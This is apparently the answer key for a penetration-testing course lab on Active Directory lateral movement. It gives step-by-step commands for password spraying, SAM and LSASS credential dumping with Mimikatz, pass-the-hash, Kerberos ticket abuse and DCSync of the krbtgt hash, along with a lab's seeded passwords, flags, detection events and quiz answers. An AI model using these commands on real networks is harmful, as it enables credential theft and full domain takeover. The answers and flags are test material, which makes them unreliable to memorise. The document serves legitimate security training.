# Answers: Lateral Movement in Active Directory — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 19 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Commands assume Kali at
`192.168.57.5`, DC `DC01` = `192.168.57.10` (`corp.local`), member `FILES01` = `192.168.57.20`, foothold
`jadams` / `Autumn2026!`, with `/etc/hosts` and clock set per the lab setup. Hashes and ticket blobs
below are **illustrative** — yours will match your VM, not these samples. The planted flags are:

```
FLAG_FILES01{first-hop-remote-exec}
FLAG_DA{captured-the-domain-admin}
FLAG_DC{domain-dominance-via-dcsync}
```

The seeded (lab) secrets, for reference while checking your loot:
`jadams` = `Autumn2026!` · local `Administrator` on FILES01 = `L0calAdm!nReused` · `dadmin` (Domain
Admin) = `D0mAdm!nSecret2026`.

## Exercise 1 — Find where your credential is admin

Spray the foothold credential and read where you are a local admin and what's reachable.

```bash
netexec smb 192.168.57.0/24 -u jadams -p 'Autumn2026!'
# SMB  192.168.57.10  445  DC01     [+] corp.local\jadams:Autumn2026!
# SMB  192.168.57.20  445  FILES01  [+] corp.local\jadams:Autumn2026! (Pwn3d!)
netexec winrm 192.168.57.0/24 -u jadams -p 'Autumn2026!'
# WINRM 192.168.57.20 5985 FILES01  [+] corp.local\jadams:Autumn2026! (Pwn3d!)
```

The `(Pwn3d!)` next to `FILES01` means `jadams` is a **local admin** there (the lab places `jadams` in
`FILES01`'s local Administrators group — a common "helpdesk admin on the file server" mistake). `DC01`
shows `[+]` (valid auth) but **no** `(Pwn3d!)` — `jadams` is a normal domain user on the DC. Confirm open
ports:

```bash
netexec smb 192.168.57.20            # 445 open, signing status shown
nmap -p135,445,5985,5986 192.168.57.20   # 135 (DCOM/WMI), 445 (SMB), 5985 (WinRM) open
```

**Answer:** `jadams` is local admin on **FILES01** (ports 135/445/5985 open); not admin on `DC01`.

## Exercise 2 — First hop and the FILES01 flag

Two protocols, two footprints. **WinRM (runs as the user, clean PS session):**

```bash
evil-winrm -i 192.168.57.20 -u jadams -p 'Autumn2026!'
*Evil-WinRM* PS C:\Users\jadams\Documents> whoami
corp\jadams
*Evil-WinRM* PS C:\> type C:\Flags\FLAG_FILES01.txt
FLAG_FILES01{first-hop-remote-exec}
```

**WMI (runs as the user, no service, semi-interactive):**

```bash
impacket-wmiexec corp.local/jadams:'Autumn2026!'@192.168.57.20
C:\> whoami
corp\jadams
```

**PsExec (creates a service → SYSTEM; needed later for LSASS):**

```bash
impacket-psexec corp.local/jadams:'Autumn2026!'@192.168.57.20
C:\Windows\system32> whoami
nt authority\system
```

**Artifacts to record:** PsExec → System **7045** / Security **4697** (service `PSEXESVC` installed),
file write to `ADMIN$`, named-pipe access **5145**. WMI → WMI-Activity/Operational **5857/5860**, a
`cmd.exe` child of `WmiPrvSE.exe` (**4688**). WinRM → **4624 Type 3** to `wsmprovhost.exe`, WinRM/Op
**91/168**. All three produce a **Type 3 (network) logon 4624** for `jadams`.

**Answer:** `FLAG_FILES01{first-hop-remote-exec}`; `wmiexec`/`evil-winrm` land as `corp\jadams`, `psexec`
as `nt authority\system`.

## Exercise 3 — Loot FILES01 and Pass-the-Hash

Dump the local SAM to recover the built-in `Administrator` NT hash. From Kali with `jadams` (local admin):

```bash
impacket-secretsdump corp.local/jadams:'Autumn2026!'@192.168.57.20
# ... [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:5fbc3d5...<32hex>...e91a:::
# or, equivalently:
netexec smb 192.168.57.20 -u jadams -p 'Autumn2026!' --sam
```

Take the 32-hex NT hash after the `500:...:` line (LM is the blank `aad3b4...` placeholder). **Pass it**
— no password:

```bash
NT=5fbc3d5...e91a
impacket-psexec  -hashes :$NT corp.local/Administrator@192.168.57.20   # SYSTEM shell by hash
impacket-wmiexec -hashes :$NT corp.local/Administrator@192.168.57.20
evil-winrm -i 192.168.57.20 -u Administrator -H $NT
```

Check reuse across the subnet (the lab reuses the FILES01 local admin password, so a second member would
also go `Pwn3d!` — here DC01 has its own and will not):

```bash
netexec smb 192.168.57.0/24 -u Administrator -H $NT --local-auth
```

**Why it works:** NTLM authentication proves knowledge of the account secret by encrypting the server's
challenge with the **NT hash**; the cleartext is never transmitted or required. Possessing the hash is
therefore functionally equivalent to possessing the password for NTLM. (The built-in `Administrator`,
RID 500, is also exempt from the remote-UAC token filter, so PtH to it works over the network where a
cloned local admin would be filtered.)

**Answer:** local `Administrator` NT hash recovered from SAM; admin shell obtained with `-hashes :<nt>` /
`evil-winrm -H` and **no password**.

## Exercise 4 — Capture the Domain Admin from LSASS

A `dadmin` session is resident in LSASS (the `DASession` scheduled task). You need **SYSTEM** to read
LSASS — use the PsExec/by-hash shell from Exercise 3 (SYSTEM), or run Mimikatz on the box. Stage the
pinned `mimikatz.exe` to `FILES01` (via the evil-winrm `upload`, or an SMB share), then:

```
C:\> mimikatz.exe
mimikatz # privilege::debug
Privilege '20' OK
mimikatz # sekurlsa::logonpasswords
Authentication Id : ... 
User Name         : dadmin
Domain            : CORP
   * NTLM     : b4b9b02e6f09a9bd760f388b67351e2b
   * SHA1     : ...
   wdigest   :
   * Password : D0mAdm!nSecret2026        <- cleartext present on this build/session
```

(From Kali you can instead parse LSASS remotely: `netexec smb 192.168.57.20 -u Administrator -H $NT -M
lsassy` or `--lsa` — results vary with build/Credential Guard.) Now use the recovered DA identity to read
the DA-only flag:

```bash
impacket-wmiexec -hashes :b4b9b02e6f09a9bd760f388b67351e2b corp.local/dadmin@192.168.57.20
C:\> whoami && type C:\Flags\FLAG_DA.txt
corp\dadmin
FLAG_DA{captured-the-domain-admin}
```

`jadams` and the local `Administrator` cannot read `FLAG_DA.txt` (its ACL grants only
`CORP\Domain Admins`); reading it proves you are operating as the Domain Admin.

**Answer:** `dadmin` NT hash `b4b9b02e...` (and cleartext `D0mAdm!nSecret2026`) recovered from LSASS;
`FLAG_DA{captured-the-domain-admin}` read as `corp\dadmin`.

## Exercise 5 — Overpass-the-Hash / Pass-the-Ticket

Move again, but with **Kerberos**. Convert `dadmin`'s NT hash to a TGT, then authenticate with the
ticket. Make sure the clock is synced and the FQDN resolves (lab setup step 4).

```bash
sudo ntpdate 192.168.57.10
impacket-getTGT corp.local/dadmin -hashes :b4b9b02e6f09a9bd760f388b67351e2b
# [*] Saving ticket in dadmin.ccache
export KRB5CCNAME=dadmin.ccache
klist
# Ticket cache: FILE:dadmin.ccache  ... krbtgt/CORP.LOCAL@CORP.LOCAL

# Authenticate with the ticket only (-k -no-pass): NOTE the FQDN, not the IP
impacket-wmiexec -k -no-pass corp.local/dadmin@files01.corp.local
C:\> whoami
corp\dadmin
```

On-host equivalent (Mimikatz overpass-the-hash spawning a ticket-holding shell):

```
mimikatz # sekurlsa::pth /user:dadmin /domain:corp.local /ntlm:b4b9b02e... /run:powershell.exe
# in the new window: klist shows the TGT; then  winrs -r:files01.corp.local cmd  uses Kerberos
```

**Why FQDN, not IP:** Kerberos service tickets are requested for an **SPN** built from the target's
hostname (e.g. `cifs/files01.corp.local`). Pointing `-k` at `192.168.57.20` yields no matching SPN and
fails (`KRB_AP_ERR_*`); the name must resolve (hence `/etc/hosts` / DC as DNS) and the clock must be
within ~5 minutes (else `KRB_AP_ERR_SKEW`).

**Answer:** TGT for `dadmin` in `dadmin.ccache` (`klist` confirms `krbtgt/CORP.LOCAL`); command executed
on `files01.corp.local` with `-k -no-pass`, no password/hash on the final command.

## Exercise 6 — Capstone: DCSync and the DC flag

With `dadmin` (a Domain Admin → holds `DS-Replication-Get-Changes`/`-All`), ask the DC to **replicate**
secrets to you — **DCSync** — without logging on to it. By hash, ticket, or cleartext:

```bash
# Just the crown jewel first:
impacket-secretsdump -hashes :b4b9b02e6f09a9bd760f388b67351e2b corp.local/dadmin@192.168.57.10 \
  -just-dc-user corp.local/krbtgt
# krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<krbtgt-nt-hash>:::

# Whole domain (every account, including all Domain Admins) = total compromise:
impacket-secretsdump -k -no-pass corp.local/dadmin@dc01.corp.local -just-dc
```

Mimikatz on a Windows host: `lsadump::dcsync /domain:corp.local /user:krbtgt`.

Now retrieve the DC flag as a domain admin (any remote-exec protocol against the DC, authenticated as
`dadmin`):

```bash
impacket-wmiexec -k -no-pass corp.local/dadmin@dc01.corp.local
C:\> type C:\Flags\FLAG_DC.txt
FLAG_DC{domain-dominance-via-dcsync}
```

**What the krbtgt hash buys:** it is the key that signs **every** TGT in the domain. With it an attacker
forges a **Golden Ticket** — a valid TGT for any principal (even a non-existent "admin"), accepted by the
whole domain until the krbtgt password is rotated **twice**. That is domain-wide, long-lived persistence,
which is why DCSyncing krbtgt is the real "game over," beyond reading one flag.

**Detection + mitigation table** (the deliverable that ends `movement.md`):

| Hop / technique | Detection signal | Mitigation |
|---|---|---|
| PsExec (Ex 2/3) | 7045 / 4697 service install, 5145 `ADMIN$`/`\PSEXESVC`, 4624 T3 | Reduce local-admin sprawl; SMB signing; alert on new services |
| WMI exec (Ex 2) | WMI-Activity 5857/5860; `cmd` child of `WmiPrvSE.exe` (4688) | Restrict DCOM/WMI remote; Sysmon process-tree alerts |
| WinRM (Ex 2) | 4624 T3 → `wsmprovhost.exe`; WinRM/Op 91/168 | Limit `Remote Management Users`; JEA; log remoting |
| Pass-the-Hash (Ex 3) | 4624 T3 NTLM where Kerberos expected; mass 4625 on spray | **LAPS** (unique local admin pw); disable/limit NTLM; Protected Users |
| OPtH / PtT (Ex 5) | 4768 RC4 (etype 0x17) TGT; 4648 explicit creds; 4769 oddities | AES-only; Credential Guard; short TGT lifetime; Protected Users |
| LSASS harvest (Ex 4) | 4656/4663 & Sysmon 10 handle to `lsass.exe`; mimikatz 4688/Sysmon 1 | Credential Guard; RDP Restricted Admin; tiered admin (no DA on members) |
| DCSync (Ex 6) | **4662** with `DS-Replication-Get-Changes` GUID from a **non-DC** | Strip mis-delegated replication rights; alert on non-DC replication; rotate krbtgt x2 |

**Answer:** `krbtgt` hash (and all DA hashes) from `-just-dc`; `FLAG_DC{domain-dominance-via-dcsync}`
retrieved from `DC01`; detection/mitigation table completed; Golden Ticket explained as krbtgt-signed
domain-wide persistence.

## Dead ends worth knowing

- **`-k` against an IP** (Ex 5/6) — fails with `KRB_AP_ERR_*`; Kerberos needs the FQDN/SPN. Students lose
  time here; always target the name and fix DNS first.
- **`wmiexec`/`dcomexec` for LSASS** (Ex 4) — they run as the *user*, not SYSTEM, so `sekurlsa` fails with
  access denied. Use PsExec (SYSTEM) or escalate locally first.
- **Pasting the full secretsdump line into `-hashes`** — use only `:` + the 32-hex NT portion.
- **Non-RID-500 local admin over the network** — blocked by `LocalAccountTokenFilterPolicy`; PtH to the
  *built-in* `Administrator` (RID 500) works where a cloned admin returns `ACCESS_DENIED`.
- **Skipping the loot step** — landing on `FILES01` and not dumping LSASS means never finding `dadmin`.
  The next credential is almost always already on the box you just took.

## Self-check quiz

1. Why can you authenticate over NTLM with only an account's NT hash, never knowing the password?
2. Distinguish **pass-the-hash**, **overpass-the-hash (pass-the-key)**, and **pass-the-ticket**. Which two
   use Kerberos?
3. Which of PsExec, WMI exec, WinRM, and DCOM give you a **SYSTEM** context by default, and which run as
   the calling user? Why does that distinction matter for dumping LSASS?
4. You have a domain user's NT hash and `-k -no-pass` against `192.168.57.20` fails with a Kerberos error.
   Name two likely causes and their fixes.
5. What does `(Pwn3d!)` from NetExec indicate, and what does its absence next to a `[+]` line mean?
6. What rights make **DCSync** possible, which groups hold them by default, and why does DCSync not require
   logging on to the DC?
7. Why is the **`krbtgt`** hash the most valuable secret in the domain, and what must a defender do to
   invalidate a Golden Ticket forged from it?
8. Give the primary Windows event ID(s) that distinguish a **PsExec** hop from a **WinRM** hop.
9. How does **LAPS** specifically defeat the fleet-wide pass-the-hash you performed in Exercise 3?
10. In Exercise 4 a Domain Admin's credentials were recoverable on a member server. Which mitigation is
    designed precisely to stop a DA credential from ever being exposed there, and how?

### Quiz answers

1. NTLM is challenge-response: the client proves knowledge of the secret by encrypting the server's
   challenge with the **NT hash**. The cleartext is never sent or needed at authentication time, so the
   hash alone completes it.
2. **PtH** replays the NT **hash** over **NTLM**. **Overpass-the-hash** uses the NT/AES **key** to request
   a fresh Kerberos **TGT** (then moves with Kerberos). **PtT** replays a **ticket** (TGT/TGS) already
   minted. Overpass and PtT use Kerberos; PtH uses NTLM.
3. **PsExec** (and `smbexec`) create a Windows service and run as **SYSTEM**; **WMI**, **WinRM**, and
   **DCOM** run as the **calling user**. Reading LSASS (`sekurlsa::logonpasswords`) requires SYSTEM/debug,
   so you need a PsExec-style SYSTEM shell or a local escalation first.
4. (a) **Targeting the IP** — Kerberos needs the SPN/FQDN; use `files01.corp.local` and fix DNS
   (`/etc/hosts` or DC as resolver). (b) **Clock skew** >5 min — `KRB_AP_ERR_SKEW`; sync with
   `ntpdate`/`rdate` to the DC. (Also: NTLM-only hash can't be used with `-k`; convert via `getTGT` first.)
5. `(Pwn3d!)` means the credential is a **local administrator** on that host (admin access confirmed). A
   bare `[+]` means the credential **authenticated** but is not a local admin there.
6. **DS-Replication-Get-Changes** and **DS-Replication-Get-Changes-All**. Held by default by **Domain
   Admins**, **Enterprise Admins**, **Administrators**, and **Domain Controllers**. DCSync uses the DRS
   replication protocol (MS-DRSR) to *ask the DC to replicate* secrets as a peer DC would — a legitimate
   directory operation, so no interactive/remote logon to the DC is needed.
7. `krbtgt` is the key that signs **every TGT** in the domain; holding it lets an attacker forge a
   **Golden Ticket** for any identity, valid until the krbtgt password is rotated. Because tickets already
   issued remain valid across one rotation, the defender must rotate **krbtgt twice** to fully invalidate
   forged tickets.
8. **PsExec:** service install — **7045** (System) / **4697** (Security), plus 5145 on `\PSEXESVC`.
   **WinRM:** **4624 Type 3** into `wsmprovhost.exe` with WinRM/Operational **91/168**. (Both share a
   Type-3 4624; the service-install vs. `wsmprovhost` distinction is the tell.)
9. LAPS randomises and regularly rotates **each machine's local Administrator password**, so the SAM hash
   you dump from one host is unique to that host and will not `(Pwn3d!)` any other — eliminating the
   one-hash-owns-the-fleet reuse PtH relied on.
10. **Tiered administration** (with Credential Guard / Protected Users / RDP Restricted Admin). Tiering
    forbids a Tier-0 (Domain Admin) credential from ever logging on to a Tier-1/2 host, so it never lands
    in that host's LSASS; Credential Guard and Protected Users further prevent reusable secrets from being
    stored or extracted there.
